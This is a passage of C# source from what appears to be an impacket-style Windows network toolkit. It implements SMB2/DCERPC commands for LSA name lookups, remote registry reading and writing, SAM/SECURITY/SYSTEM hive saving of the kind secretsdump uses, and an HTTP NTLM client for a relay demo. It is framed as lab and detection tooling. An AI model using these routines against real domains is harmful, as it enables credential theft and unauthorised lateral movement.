        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string[] names = args.Length > ci ? args[ci++].Split(',') : new[] { "Administrator", "Guest", "Domain Admins" };
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        IReadOnlyList<LsaResolvedName> resolved = Lsat.LookupNames2(pipe, policy.Handle, names);
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Name lookups (LookupNames2) on {host}:");
        foreach (LsaResolvedName r in resolved)
        {
            bool ok = r.Use != SidNameUse.Unknown && r.Use != SidNameUse.Invalid && !string.IsNullOrEmpty(r.Sid);
            Console.WriteLine($"  {r.InputName,-20} {(ok ? $"{r.Sid} ({r.Use})" : "(unresolved)")}");
        }

        return 0;
    }

    case "rpc-lookupnames3":
    {
        // Name->SID recon via lsat LsarLookupNames3 (opnum 68) — the variant current Windows
        // clients use. The EX2 translated-SID records return the full SID per entry.
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: rpc-lookupnames3 <[domain/]user[:password]@host> [names-csv] [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string[] names = args.Length > ci ? args[ci++].Split(',') : new[] { "Administrator", "Guest", "Domain Admins" };
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        IReadOnlyList<LsaResolvedName> resolved = Lsat.LookupNames3(pipe, policy.Handle, names);
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Name lookups (LookupNames3) on {host}:");
        foreach (LsaResolvedName r in resolved)
        {
            bool ok = r.Use != SidNameUse.Unknown && r.Use != SidNameUse.Invalid && !string.IsNullOrEmpty(r.Sid);
            Console.WriteLine($"  {r.InputName,-20} {(ok ? $"{r.Sid} ({r.Use})" : "(unresolved)")}");
        }

        return 0;
    }

    case "rpc-reg":
    {
        // Remote-registry recon via winreg (MS-RRP): open HKLM, read its version,
        // open a subkey, then release the handles. The impacket reg.py surface.
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: rpc-reg <[domain/]user[:password]@host> [subkey] [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string subKey = args.Length > ci ? args[ci++] : @"SOFTWARE\Microsoft\Windows NT\CurrentVersion";
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Winreg.Pipe);
        pipe.Bind(DcerpcInterface.Winreg);

        Console.WriteLine($"Remote registry on {host}:");
        ScHandleResult hklm = Winreg.OpenHklm(pipe);
        Console.WriteLine($"  OpenHKLM:   {(hklm.Success ? "OK" : $"0x{hklm.ReturnCode:X8}")}");
        if (hklm.Success)
        {
            (uint version, uint vStatus) = Winreg.GetVersion(pipe, hklm.Handle);
            Console.WriteLine($"  GetVersion: {(vStatus == 0 ? version.ToString() : $"0x{vStatus:X8}")}");

            ScHandleResult key = Winreg.OpenKey(pipe, hklm.Handle, subKey);
            Console.WriteLine($"  OpenKey {subKey}: {(key.Success ? "OK" : $"0x{key.ReturnCode:X8}")}");
            if (key.Success)
            {
                Winreg.CloseKey(pipe, key.Handle);
            }

            Winreg.CloseKey(pipe, hklm.Handle);
        }

        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-regquery":
    {
        // Read a named registry value via winreg: OpenHKLM -> OpenKey(subkey) ->
        // BaseRegQueryValue(value). The reg.py "reg query KEY -v VALUE" recon.
        const string rqUsage = "usage: rpc-regquery <[domain/]user[:password]@host> <subkey> <value> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, rqUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci + 1 >= args.Length) { Console.Error.WriteLine(rqUsage); return 2; }
        string subKey = args[ci++];
        string valueName = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Winreg.Pipe);
        pipe.Bind(DcerpcInterface.Winreg);

        ScHandleResult hklm = Winreg.OpenHklm(pipe);
        if (!hklm.Success)
        {
            Console.Error.WriteLine($"OpenHKLM failed: 0x{hklm.ReturnCode:X8}");
            return 1;
        }

        ScHandleResult key = Winreg.OpenKey(pipe, hklm.Handle, subKey);
        if (!key.Success)
        {
            Console.Error.WriteLine($"OpenKey {subKey} failed: 0x{key.ReturnCode:X8}");
            return 1;
        }

        Winreg.RegValue value = Winreg.QueryValue(pipe, key.Handle, valueName);
        Winreg.CloseKey(pipe, key.Handle);
        Winreg.CloseKey(pipe, hklm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        if (!value.Success)
        {
            Console.WriteLine($"HKLM\\{subKey} : {valueName} -> query failed 0x{value.ReturnCode:X8}");
            return 0;
        }

        Console.WriteLine($"HKLM\\{subKey}");
        Console.WriteLine($"  {valueName}  ({value.TypeName})  =  {value.AsText}");
        return 0;
    }

    case "rpc-regenum":
    {
        // Enumerate all values under a registry key via winreg BaseRegEnumValue
        // (reg.py "reg query KEY" — list the key's values). OpenHKLM -> OpenKey -> loop.
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: rpc-regenum <[domain/]user[:password]@host> [subkey] [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string subKey = args.Length > ci ? args[ci++] : @"SOFTWARE\Microsoft\Windows NT\CurrentVersion";
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Winreg.Pipe);
        pipe.Bind(DcerpcInterface.Winreg);

        ScHandleResult hklm = Winreg.OpenHklm(pipe);
        if (!hklm.Success)
        {
            Console.Error.WriteLine($"OpenHKLM failed: 0x{hklm.ReturnCode:X8}");
            return 1;
        }

        ScHandleResult key = Winreg.OpenKey(pipe, hklm.Handle, subKey);
        if (!key.Success)
        {
            Console.Error.WriteLine($"OpenKey {subKey} failed: 0x{key.ReturnCode:X8}");
            return 1;
        }

        IReadOnlyList<Winreg.RegNamedValue> values = Winreg.EnumerateValues(pipe, key.Handle);
        Winreg.CloseKey(pipe, key.Handle);
        Winreg.CloseKey(pipe, hklm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"HKLM\\{subKey}  ({values.Count} values):");
        foreach (Winreg.RegNamedValue v in values)
        {
            Console.WriteLine($"  {v.Name,-20} ({v.TypeName})  =  {v.AsText}");
        }

        return 0;
    }

    case "rpc-regkeys":
    {
        // Enumerate a registry key's subkeys via winreg BaseRegEnumKey (reg.py key walk):
        // OpenHKLM -> OpenKey -> loop dwIndex until ERROR_NO_MORE_ITEMS.
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: rpc-regkeys <[domain/]user[:password]@host> [subkey] [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string subKey = args.Length > ci ? args[ci++] : @"SOFTWARE\Microsoft";
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Winreg.Pipe);
        pipe.Bind(DcerpcInterface.Winreg);

        ScHandleResult hklm = Winreg.OpenHklm(pipe);
        if (!hklm.Success)
        {
            Console.Error.WriteLine($"OpenHKLM failed: 0x{hklm.ReturnCode:X8}");
            return 1;
        }

        ScHandleResult key = Winreg.OpenKey(pipe, hklm.Handle, subKey);
        if (!key.Success)
        {
            Console.Error.WriteLine($"OpenKey {subKey} failed: 0x{key.ReturnCode:X8}");
            return 1;
        }

        IReadOnlyList<string> subkeys = Winreg.EnumerateKeys(pipe, key.Handle);
        Winreg.CloseKey(pipe, key.Handle);
        Winreg.CloseKey(pipe, hklm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"HKLM\\{subKey}  ({subkeys.Count} subkeys):");
        foreach (string k in subkeys)
        {
            Console.WriteLine($"  {k}");
        }

        return 0;
    }

    case "rpc-reginfo":
    {
        // Read a registry key's metadata via winreg BaseRegQueryInfoKey: subkey/value counts,
        // longest name lengths, security-descriptor size, last-write time.
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: rpc-reginfo <[domain/]user[:password]@host> [subkey] [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string subKey = args.Length > ci ? args[ci++] : "SOFTWARE";
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Winreg.Pipe);
        pipe.Bind(DcerpcInterface.Winreg);

        ScHandleResult hklm = Winreg.OpenHklm(pipe);
        if (!hklm.Success)
        {
            Console.Error.WriteLine($"OpenHKLM failed: 0x{hklm.ReturnCode:X8}");
            return 1;
        }

        ScHandleResult key = Winreg.OpenKey(pipe, hklm.Handle, subKey);
        if (!key.Success)
        {
            Console.Error.WriteLine($"OpenKey {subKey} failed: 0x{key.ReturnCode:X8}");
            return 1;
        }

        Winreg.RegKeyInfo info = Winreg.QueryInfoKey(pipe, key.Handle);
        Winreg.CloseKey(pipe, key.Handle);
        Winreg.CloseKey(pipe, hklm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        if (!info.Success)
        {
            Console.Error.WriteLine($"BaseRegQueryInfoKey failed: 0x{info.Status:X8}");
            return 1;
        }

        Console.WriteLine($"HKLM\\{subKey}:");
        Console.WriteLine($"  subkeys            : {info.SubKeys}  (longest name {info.MaxSubKeyLen} bytes)");
        Console.WriteLine($"  values             : {info.Values}  (longest name {info.MaxValueNameLen} bytes, longest data {info.MaxValueLen} bytes)");
        Console.WriteLine($"  security descriptor: {info.SecurityDescriptorSize} bytes");
        Console.WriteLine($"  last write (UTC)   : {(info.LastWriteUtc?.ToString("u") ?? "(not reported)")}");

        return 0;
    }

    case "rpc-regadd":
    {
        // reg.py "reg add": winreg OpenHKLM -> BaseRegCreateKey(subkey) and, if a value is given,
        // BaseRegSetValue. CreateKey sends dwOptions = REG_OPTION_NON_VOLATILE (0, what a real
        // reg.exe sends; impacket sends VOLATILE) — see WIRE_DIFF. Lab-only (write).
        const string raUsage =
            "usage: rpc-regadd <[domain/]user[:password]@host> <subkey> [value type=sz data] [port]\n  type: sz | dword";
        Creds _c = Creds.ResolveOrExit(args, 1, raUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(raUsage); return 2; }
        string subKey = args[ci++];
        string? valueName = args.Length > ci ? args[ci++] : null;
        string regType = args.Length > ci ? args[ci++] : "sz";
        string data = args.Length > ci ? args[ci++] : string.Empty;
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated) { Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}"); return 1; }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Winreg.Pipe);
        pipe.Bind(DcerpcInterface.Winreg);

        ScHandleResult hklm = Winreg.OpenHklm(pipe);
        if (!hklm.Success) { Console.Error.WriteLine($"OpenHKLM failed: 0x{hklm.ReturnCode:X8}"); return 1; }

        ScHandleResult key = Winreg.CreateKey(pipe, hklm.Handle, subKey);
        Console.WriteLine($"BaseRegCreateKey HKLM\\{subKey} -> 0x{key.ReturnCode:X8}" + (key.Success ? " (ok)" : ""));
        if (key.Success && valueName is not null)
        {
            (uint type, byte[] packed) = regType.ToLowerInvariant() == "dword"
                ? (Winreg.RegDword, Winreg.PackDword(uint.Parse(data)))
                : (Winreg.RegSz, Winreg.PackSz(data));
            uint setRc = Winreg.SetValue(pipe, key.Handle, valueName, type, packed);
            Console.WriteLine($"BaseRegSetValue {valueName} ({(type == Winreg.RegDword ? "REG_DWORD" : "REG_SZ")}) -> 0x{setRc:X8}" + (setRc == 0 ? " (ok)" : ""));
        }

        if (key.Success) Winreg.CloseKey(pipe, key.Handle);
        Winreg.CloseKey(pipe, hklm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-regdel":
    {
        // reg.py "reg delete": winreg OpenHKLM -> BaseRegDeleteValue (if a value is named) else
        // BaseRegDeleteKey(subkey). Lab-only (write).
        const string rdUsage = "usage: rpc-regdel <[domain/]user[:password]@host> <subkey> [value] [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, rdUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(rdUsage); return 2; }
        string subKey = args[ci++];
        string? valueName = args.Length > ci ? args[ci++] : null;
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated) { Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}"); return 1; }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Winreg.Pipe);
        pipe.Bind(DcerpcInterface.Winreg);

        ScHandleResult hklm = Winreg.OpenHklm(pipe);
        if (!hklm.Success) { Console.Error.WriteLine($"OpenHKLM failed: 0x{hklm.ReturnCode:X8}"); return 1; }

        if (valueName is not null)
        {
            ScHandleResult key = Winreg.OpenKey(pipe, hklm.Handle, subKey);
            if (!key.Success) { Console.Error.WriteLine($"OpenKey {subKey} failed: 0x{key.ReturnCode:X8}"); return 1; }
            uint rc = Winreg.DeleteValue(pipe, key.Handle, valueName);
            Console.WriteLine($"BaseRegDeleteValue HKLM\\{subKey} : {valueName} -> 0x{rc:X8}" + (rc == 0 ? " (ok)" : ""));
            Winreg.CloseKey(pipe, key.Handle);
        }
        else
        {
            uint rc = Winreg.DeleteKey(pipe, hklm.Handle, subKey);
            Console.WriteLine($"BaseRegDeleteKey HKLM\\{subKey} -> 0x{rc:X8}" + (rc == 0 ? " (ok)" : ""));
        }

        Winreg.CloseKey(pipe, hklm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-regsave":
    {
        // reg.py / secretsdump hive-grab: winreg OpenHKLM -> OpenKey(subkey) -> BaseRegSaveKey to a
        // file on the SERVER. This is the exact mechanism secretsdump/regsecrets use to dump the
        // SAM/SECURITY/SYSTEM hives, so it carries strong detection value. Lab-only (write).
        const string rsUsage = "usage: rpc-regsave <[domain/]user[:password]@host> <subkey> <server-file-path> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, rsUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci + 1 >= args.Length) { Console.Error.WriteLine(rsUsage); return 2; }
        string subKey = args[ci++];
        string serverFile = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated) { Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}"); return 1; }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Winreg.Pipe);
        pipe.Bind(DcerpcInterface.Winreg);

        ScHandleResult hklm = Winreg.OpenHklm(pipe);
        if (!hklm.Success) { Console.Error.WriteLine($"OpenHKLM failed: 0x{hklm.ReturnCode:X8}"); return 1; }

        ScHandleResult key = Winreg.OpenKey(pipe, hklm.Handle, subKey);
        if (!key.Success) { Console.Error.WriteLine($"OpenKey {subKey} failed: 0x{key.ReturnCode:X8}"); return 1; }

        uint rc = Winreg.SaveKey(pipe, key.Handle, serverFile);
        Console.WriteLine($"BaseRegSaveKey HKLM\\{subKey} -> {serverFile} : 0x{rc:X8}" + (rc == 0 ? " (ok)" : ""));

        Winreg.CloseKey(pipe, key.Handle);
        Winreg.CloseKey(pipe, hklm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "smb2-ls":
    {
        // Directory listing over SMB2: TREE_CONNECT + CREATE(dir) + QUERY_DIRECTORY + CLOSE.
        const string lsUsage = "usage: smb2-ls <[domain/]user[:password]@host> <share> [path] [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, lsUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(lsUsage); return 2; }
        string share = args[ci++];
        string path = args.Length > ci ? args[ci++] : string.Empty;
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult tree = client.TreeConnect($@"\\{host}\{share}");
        if (!tree.Connected)
        {
            Console.Error.WriteLine($"Tree connect failed: {NtStatus.Describe(tree.Status)}");
            return 1;
        }

        IReadOnlyList<Smb2DirectoryEntry> entries = client.ListDirectory(tree.TreeId, path);
        client.TreeDisconnect(tree.TreeId);

        string display = string.IsNullOrEmpty(path) ? $@"\\{host}\{share}" : $@"\\{host}\{share}\{path}";
        Console.WriteLine($"Listing {display} ({entries.Count} entries):");
        foreach (Smb2DirectoryEntry e in entries)
        {
            Console.WriteLine($"  {(e.IsDirectory ? "<DIR>" : "     ")} {e.EndOfFile,12} {e.Name}");
        }

        return 0;
    }

    case "smb2-info":
    {
        // File-system info over SMB2: CREATE(root) + QUERY_INFO (volume + size).
        const string siUsage = "usage: smb2-info <[domain/]user[:password]@host> <share> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, siUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(siUsage); return 2; }
        string share = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult tree = client.TreeConnect($@"\\{host}\{share}");
        (Smb2VolumeInfo volume, Smb2FsSizeInfo size) = client.QueryFileSystemInfo(tree.TreeId);
        client.TreeDisconnect(tree.TreeId);

        Console.WriteLine($@"Filesystem info for \\{host}\{share}:");
        Console.WriteLine($"  Volume label:  {(string.IsNullOrEmpty(volume.Label) ? "(none)" : volume.Label)}");
        Console.WriteLine($"  Volume serial: 0x{volume.SerialNumber:x8}");
        Console.WriteLine($"  Total space:   {size.TotalBytes / (1024 * 1024)} MiB");
        Console.WriteLine($"  Free space:    {size.AvailableBytes / (1024 * 1024)} MiB");
        return 0;
    }

    case "smb-attrib":
    case "smb-attrib-set":
    {
        // attrib.py: query or set a file/directory's DOS attributes over pure SMB2
        // (QUERY_INFO / SET_INFO FileBasicInformation). Benign.
        //   smb-attrib     <host> <share> <path> <user> <password> [domain] [port]
        //   smb-attrib-set <host> <share> <path> <user> <password> <attrs> [domain] [port]
        // <attrs>: letters among R(eadonly) H(idden) S(ystem) A(rchive) N(ormal) T(emporary), or "clear".
        bool setMode = args[0] == "smb-attrib-set";
        string atUsage = setMode
            ? "usage: smb-attrib-set <[domain/]user[:password]@host> <share> <path> <attrs> [port]"
            : "usage: smb-attrib <[domain/]user[:password]@host> <share> <path> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, atUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci + 1 >= args.Length || (setMode && ci + 2 >= args.Length))
        {
            Console.Error.WriteLine(atUsage);
            return 2;
        }

        string share = args[ci++];
        string path = args[ci++].Replace('/', '\\').TrimStart('\\');
        string attrSpec = setMode ? args[ci++] : string.Empty;
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        static string Format(Smb2FileAttributes a) =>
            (a.HasFlag(Smb2FileAttributes.ReadOnly) ? "R" : "-") +
            (a.HasFlag(Smb2FileAttributes.Hidden) ? "H" : "-") +
            (a.HasFlag(Smb2FileAttributes.System) ? "S" : "-") +
            (a.HasFlag(Smb2FileAttributes.Directory) ? "D" : "-") +
            (a.HasFlag(Smb2FileAttributes.Archive) ? "A" : "-") +
            (a.HasFlag(Smb2FileAttributes.Normal) ? "N" : "-") +
            (a.HasFlag(Smb2FileAttributes.Temporary) ? "T" : "-");

        static Smb2FileAttributes Parse(string spec)
        {
            if (spec.Equals("clear", StringComparison.OrdinalIgnoreCase) || spec.Equals("none", StringComparison.OrdinalIgnoreCase))
                return Smb2FileAttributes.Normal;
            Smb2FileAttributes a = 0;
            foreach (char c in spec.ToUpperInvariant())
            {
                a |= c switch
                {
                    'R' => Smb2FileAttributes.ReadOnly,
                    'H' => Smb2FileAttributes.Hidden,
                    'S' => Smb2FileAttributes.System,
                    'A' => Smb2FileAttributes.Archive,
                    'N' => Smb2FileAttributes.Normal,
                    'T' => Smb2FileAttributes.Temporary,
                    _ => 0,
                };
            }
            return a == 0 ? Smb2FileAttributes.Normal : a;
        }

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult tree = client.TreeConnect($@"\\{host}\{share}");
        // Open with only the access we need, and no create-option restriction (works on a dir too).
        Smb2AccessMask access = setMode ? Smb2AccessMask.FileWriteAttributes : Smb2AccessMask.FileReadAttributes;
        Smb2CreateResult open = client.Create(tree.TreeId, path, access, Smb2CreateDisposition.Open, 0);
        if (!open.Succeeded)
        {
            Console.Error.WriteLine($"Could not open '{path}': {NtStatus.Describe(open.Status)}");
            client.TreeDisconnect(tree.TreeId);
            return 1;
        }

        try
        {
            if (setMode)
            {
                Smb2FileAttributes want = Parse(attrSpec);
                uint rc = client.SetInfo(tree.TreeId, open.Response.FileId, Smb2InfoType.File,
                    (byte)Smb2FileInfoType.FileBasicInformation, FileBasicInformation.ForAttributes(want));
                if (rc != NtStatus.Success)
                {
                    Console.Error.WriteLine($"SET_INFO failed: {NtStatus.Describe(rc)}");
                    return 1;
                }

                Console.WriteLine($@"Set {Format(want)}  \\{host}\{share}\{path}");
            }
            else
            {
                byte[] buf = client.QueryInfo(tree.TreeId, open.Response.FileId, Smb2InfoType.File,
                    (byte)Smb2FileInfoType.FileBasicInformation);
                Smb2FileAttributes attrs = FileBasicInformation.ParseAttributes(buf);
                Console.WriteLine($@"{Format(attrs)}  \\{host}\{share}\{path}  (0x{(uint)attrs:x})");
            }
        }
        finally
        {
            client.Close(tree.TreeId, open.Response.FileId);
            client.TreeDisconnect(tree.TreeId);
        }

        return 0;
    }

    case "-h":
    case "--help":
    case "help":
        // `help` / `-h` with no argument: the full grouped listing.
        // `help <command>`: that command's parameters and examples.
        if (args.Length >= 2)
        {
            return CommandHelp.PrintCommand(args[1]);
        }

        CommandHelp.PrintOverview();
        return 0;

    default:
        Console.Error.WriteLine($"Unknown command '{args[0]}'. Run with no arguments for usage.");
        return 1;
}

// Decode a GPP XML file's bytes to text, honoring a UTF-8/UTF-16 BOM (GPP files are
// typically UTF-8; some are UTF-16). Falls back to UTF-8 without a BOM.
static string DecodeXml(byte[] raw)
{
    if (raw.Length >= 2 && raw[0] == 0xFF && raw[1] == 0xFE)
        return System.Text.Encoding.Unicode.GetString(raw, 2, raw.Length - 2);
    if (raw.Length >= 2 && raw[0] == 0xFE && raw[1] == 0xFF)
        return System.Text.Encoding.BigEndianUnicode.GetString(raw, 2, raw.Length - 2);
    if (raw.Length >= 3 && raw[0] == 0xEF && raw[1] == 0xBB && raw[2] == 0xBF)
        return System.Text.Encoding.UTF8.GetString(raw, 3, raw.Length - 3);
    return System.Text.Encoding.UTF8.GetString(raw);
}

// Resolve a sAMAccountName to its object DN via LDAP search (used by badsuccessor).
static string ResolveDn(DotNetPacket.Protocols.Ldap.LdapConnection ldap, string baseDn, string sam)
{
    var es = ldap.Search(baseDn,
        DotNetPacket.Protocols.Ldap.LdapFilter.AllOf(
            DotNetPacket.Protocols.Ldap.LdapFilter.PresentOf("objectClass"),
            DotNetPacket.Protocols.Ldap.LdapFilter.Equal("sAMAccountName", sam)),
        new[] { "distinguishedName" });
    return es.Count > 0 ? es[0].ObjectName : string.Empty;
}

// A minimal HTTP NTLM victim (lab demo): authenticates to the relay listener over HTTP so the whole
// HTTP->SMB relay runs on loopback. Mirrors a browser/WebDAV client doing WWW-Authenticate: NTLM.
static void HttpNtlmVictim(string host, int port, string domain, string user, string password)
{
    using var tcp = new System.Net.Sockets.TcpClient();
    tcp.Connect(host, port);
    using System.Net.Sockets.NetworkStream s = tcp.GetStream();
    s.ReadTimeout = 15_000;
    // Bare HTTP NTLM (no SPNEGO): a real browser/WebDAV client does NOT assert an NTLM MIC, since
    // there is no SPNEGO mechListMIC to back it. This is precisely what lets an HTTP victim be relayed
    // to SMB — the relay cannot forge a mechListMIC, so a MIC-asserting Type 3 would be rejected.
    var ntlm = new DotNetPacket.Protocols.Ntlm.NtlmClient { IncludeMic = false };

    void Get(string? authorization)
    {
        var sb = new System.Text.StringBuilder();
        sb.Append("GET / HTTP/1.1\r\n").Append($"Host: {host}:{port}\r\n");
        if (authorization is not null)
        {
            sb.Append("Authorization: ").Append(authorization).Append("\r\n");
        }

        sb.Append("Connection: keep-alive\r\n\r\n");
        byte[] b = System.Text.Encoding.ASCII.GetBytes(sb.ToString());
        s.Write(b, 0, b.Length);
        s.Flush();
    }

